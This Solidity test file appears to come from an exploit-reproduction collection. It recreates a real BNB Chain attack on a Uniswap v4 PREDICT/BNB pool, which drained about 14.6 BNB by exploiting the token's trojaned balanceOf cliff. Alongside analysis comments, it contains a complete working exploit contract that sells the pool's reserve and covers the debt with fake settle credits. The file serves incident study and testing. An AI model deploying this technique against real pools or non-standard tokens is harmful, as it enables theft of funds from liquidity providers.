// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

import "../basetest.sol";
import "../interface.sol";

// @KeyInfo - Total Lost : 14.599298967413452269 BNB (pool PREDICT/BNB outflow kept by the attacker)
// Attacker EOA    : 0xc21b379091235b748d90291099fae3994479bb8c
// Attack Contract : 0xf1BfA3691476a6e7872E1125C620b4dd25123991 (zero-value constructor tx, self-deploying)
// Callback Helper : 0x47e3fa7aaa89776b658a4230ed6513eac63efa2f (the real v4 unlock callback contract)
// Vulnerable      : 0xfab8d3b7830aceec3475cdab5d5fd7a482d52c57 (PREDICT, non-standard ERC20) via
//                   0x28e2ea090877bf75740558f6bfb36a5ffee9e9df (Uniswap v4 PoolManager on BNB Chain)
// Attack Tx       : https://bscscan.com/tx/0xd9e4401f1e39b5c894fcc38ac53be8cd51458fb603df57e2b4a132712b01ab82
// Chain           : BNB Chain, attack block 138432319, fork at parent 138432318

// @Info
// PREDICT verified source : https://bscscan.com/address/0xfab8d3b7830aceec3475cdab5d5fd7a482d52c57#code
// PREDICT imports a file named "@openzeppelin/contracts@5.7.0/token/ERC20/ERC20.sol" that is NOT the
// real OpenZeppelin ERC20. Its only modification is the balanceOf view:
//
//     function balanceOf(address account) public view virtual returns (uint256) {
//         if (_balances[account] >= 800000 * 10**18) {
//             return _balances[account];
//         } else {
//             return 0;
//         }
//     }
//
// Everything else (transfer, _update, _balances) is a normal ERC20, so real balances move correctly; only
// the balanceOf *view* lies, returning 0 whenever the real balance is below 800,000 PREDICT.

// @Analysis
// Uniswap v4 settles ERC20 payments by difference. Inside an unlock the payer calls sync(currency) which
// snapshots currency.balanceOf(PoolManager), then transfers tokens in, then calls settle(), and the
// manager credits the caller with balanceOf(now) - snapshot. For PREDICT this reader is the trojaned
// balanceOf above, so the snapshot and the post-transfer reading are both subject to the 800,000 cliff.
//
// At the fork block the PREDICT/BNB pool (poolId 0x356b2558...dea372c; currency0 = native BNB, currency1 =
// PREDICT, fee 75, tickSpacing 1, no hook) holds exactly 1,151,981.020357906994052522 PREDICT in the
// PoolManager, which is above the cliff, so balanceOf reads it truthfully. The attack:
//
//  1. swap: sell the whole 1,151,981.020357906994052522 PREDICT (exact input, currency1 -> currency0) and
//     receive 14.599298967413452269 native BNB. This opens a PREDICT debt equal to the amount sold and a
//     positive BNB credit.
//  2. Cover the PREDICT debt with phantom credit, in two sync/settle cycles, using PREDICT borrowed from
//     the PoolManager itself and returned in full each time:
//       take(PREDICT, q)   drops the manager's real balance just below 800,000 so balanceOf reads 0
//       sync(PREDICT)      snapshots 0
//       transfer(mgr, q)   returns the borrowed PREDICT, manager back above 800,000, balanceOf reads full
//       settle()           credits full balanceOf - 0, i.e. the manager's whole balance, for a near-zero
//                          net deposit
//     cycle 1 takes q1 = balance - (threshold - 1) and credits ~threshold; cycle 2 takes q2 = threshold - 1
//     and credits the remainder. The two credits sum to exactly the swap debt, so the PREDICT delta closes
//     at zero while the manager's real PREDICT balance is left untouched.
//  3. take(native BNB, 14.599298967413452269) to zero the BNB credit and keep the coins.
//
// Gate check (where the threshold-crossing PREDICT comes from): it is borrowed from the PoolManager via
// take() inside the same unlock and returned via transfer() before settle(). The manager's real PREDICT
// balance is unchanged at the end. take() is permissionless inside unlock (it only opens a delta that must
// be settled by the end), so this is a flash borrow from the manager, not a privileged or unobtainable
// holding. No PREDICT is dealt into the attacker; the entire debt is paid out of phantom credit on the
// manager's own pre-existing PREDICT. Confirmed on-fork below: the test deals no PREDICT and the attacker
// contract and EOA both start with zero PREDICT.
//
// Reconstruction (own contract, typed v4 calls, NOT bytecode/calldata replay): a fresh contract drives the
// real forked PoolManager and the real PREDICT token through unlock -> swap -> take/sync/transfer/settle.
// No vm.store, no vm.mock, no vm.prank of the token or the manager, no deal() of PREDICT. The 800,000 cliff
// comes entirely from PREDICT's own deployed code. Scoped to this single constructor tx; the 1,245 later
// copycat swaps that drained the refilled pool are not replayed.

address constant ATTACKER = 0xC21B379091235B748D90291099fae3994479BB8c;
address constant CALLBACK_HELPER = 0x47E3FA7AaA89776b658a4230Ed6513eac63eFa2F;
address constant PREDICT = 0xfAb8d3b7830ACEEC3475cdaB5d5Fd7A482d52C57;
address constant POOL_MANAGER = 0x28e2Ea090877bF75740558f6BFB36A5ffeE9e9dF;
address constant NATIVE_BNB = address(0); // currency0 of the pool

uint24 constant POOL_FEE = 75;
int24 constant POOL_TICK_SPACING = 1;
uint256 constant THRESHOLD = 800_000 ether; // PREDICT balanceOf cliff

// Uniswap v4 rejects price limits equal to TickMath's bounds, so use bound +/- 1.
uint160 constant V4_MAX_USABLE_SQRT_PRICE = 1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_341;

struct PoolKey {
    address currency0;
    address currency1;
    uint24 fee;
    int24 tickSpacing;
    address hooks;
}

struct SwapParams {
    bool zeroForOne;
    int256 amountSpecified;
    uint160 sqrtPriceLimitX96;
}

interface IUniswapV4PoolManager {
    function unlock(
        bytes calldata data
    ) external returns (bytes memory);
    function swap(
        PoolKey memory key,
        SwapParams memory params,
        bytes calldata hookData
    ) external returns (int256);
    function settle() external payable returns (uint256);
    function sync(
        address currency
    ) external;
    function take(
        address currency,
        address to,
        uint256 amount
    ) external;
}

contract ContractTest is BaseTestWithBalanceLog {
    string internal constant BSC_ARCHIVE = "https://bsc-mainnet.public.blastapi.io";
    uint256 internal constant ATTACK_BLOCK = 138_432_319;

    function setUp() public {
        vm.createSelectFork(BSC_ARCHIVE, ATTACK_BLOCK - 1);

        attacker = ATTACKER;

        vm.label(ATTACKER, "Attacker / Profit Receiver");
        vm.label(CALLBACK_HELPER, "Real v4 unlock callback helper");
        vm.label(PREDICT, "PREDICT (trojaned balanceOf)");
        vm.label(POOL_MANAGER, "Uniswap V4 PoolManager");
    }

    function testExploit() public balanceLog {
        // Sanity: nothing is pre-funded with PREDICT. The crossing capital is sourced on-fork.
        assertEq(IERC20(PREDICT).balanceOf(ATTACKER), 0, "attacker EOA pre-held PREDICT");

        PredictExploit exploit = new PredictExploit();
        assertEq(IERC20(PREDICT).balanceOf(address(exploit)), 0, "attack contract pre-held PREDICT");

        uint256 mgrPredictBefore = rawBalance(POOL_MANAGER);
        exploit.attack();
        uint256 mgrPredictAfter = rawBalance(POOL_MANAGER);

        // The manager's real PREDICT balance is left exactly as it was (borrow-and-return).
        assertEq(mgrPredictAfter, mgrPredictBefore, "manager PREDICT not restored");
        // No PREDICT stuck in the attack contract.
        assertEq(IERC20(PREDICT).balanceOf(address(exploit)), 0, "PREDICT stuck in attack contract");

        uint256 profit = ATTACKER.balance;
        // On-chain the pool paid out 14.599298967413452269 BNB on the single constructor tx.
        assertGe(profit, 14.5 ether, "BNB gain below expected");
        assertApproxEqAbs(profit, 14.599_298_967_413_452_269 ether, 0.01 ether, "BNB gain != on-chain figure");
    }

    // Read the manager's *real* PREDICT balance (storage-backed) regardless of the trojaned view:
    // take() always moves real balance, so below the cliff balanceOf returns 0 while the balance is real.
    // Here we only ever read it when it is >= threshold, so balanceOf is truthful.
    function rawBalance(
        address who
    ) internal view returns (uint256) {
        return IERC20(PREDICT).balanceOf(who);
    }
}

contract PredictExploit {
    IUniswapV4PoolManager private constant MANAGER = IUniswapV4PoolManager(POOL_MANAGER);

    PoolKey private poolKey = PoolKey({
        currency0: NATIVE_BNB, currency1: PREDICT, fee: POOL_FEE, tickSpacing: POOL_TICK_SPACING, hooks: address(0)
    });

    function attack() external {
        MANAGER.unlock("");
    }

    function unlockCallback(
        bytes calldata
    ) external returns (bytes memory) {
        require(msg.sender == POOL_MANAGER, "only PoolManager");

        // The pool's whole PREDICT reserve, read truthfully because it is above the cliff.
        uint256 reserve = IERC20(PREDICT).balanceOf(POOL_MANAGER);

        // 1. Sell the entire PREDICT reserve for native BNB (exact input, currency1 -> currency0).
        int256 packed = MANAGER.swap(
            poolKey,
            SwapParams({
                zeroForOne: false, amountSpecified: -int256(reserve), sqrtPriceLimitX96: V4_MAX_USABLE_SQRT_PRICE
            }),
            ""
        );
        int128 deltaBnb = int128(packed >> 128); // currency0 (native BNB) delta, positive = owed to us
        int128 deltaPredict = int128(packed); // currency1 (PREDICT) delta, negative = we owe
        uint256 bnbOut = uint256(uint128(deltaBnb));
        uint256 debt = uint256(uint128(-deltaPredict)); // PREDICT we owe == reserve

        // 2. Cover the PREDICT debt with two phantom-credit cycles, borrowing from the manager itself.
        //    Cycle credit == manager's full real balance at settle (snapshot was 0 below the cliff).
        //    Choose borrow sizes so the two credits sum to exactly `debt`.
        // We restore the manager to its full `reserve` each cycle, so each settle credits `reserve`.
        // Net credit of a cycle = reserve - borrow. Pick borrows so net1 + net2 == debt.
        // net1 = reserve - q1 = THRESHOLD - 1 ; net2 = debt - net1 ; q2 = reserve - net2.
        uint256 q1 = reserve - (THRESHOLD - 1); // drop manager to threshold-1 (balanceOf -> 0)
        uint256 net1 = reserve - q1;
        uint256 net2 = debt - net1;
        uint256 q2 = reserve - net2;

        _phantomCredit(q1);
        _phantomCredit(q2);
        // deltaPredict now nets to zero: -debt + net1 + net2 == 0.

        // 3. Take the native BNB out, zeroing the BNB credit.
        MANAGER.take(NATIVE_BNB, address(this), bnbOut);

        // Forward the proceeds to the attacker EOA.
        (bool ok,) = ATTACKER.call{value: address(this).balance}("");
        require(ok, "forward failed");
        return "";
    }

    // Borrow `amount` PREDICT from the manager (dropping its real balance below the cliff so balanceOf
    // reads 0), snapshot, return the full `amount`, then settle. The manager credits balanceOf(now) - 0,
    // i.e. its entire real balance, while our net PREDICT outflow for the cycle is zero.
    function _phantomCredit(
        uint256 amount
    ) internal {
        MANAGER.take(PREDICT, address(this), amount); // real balance moves; balanceOf(manager) -> 0
        MANAGER.sync(PREDICT); // snapshot 0
        IERC20(PREDICT).transfer(POOL_MANAGER, amount); // return it; manager back above the cliff
        MANAGER.settle(); // credit = full balanceOf - 0
    }

    receive() external payable {}
}
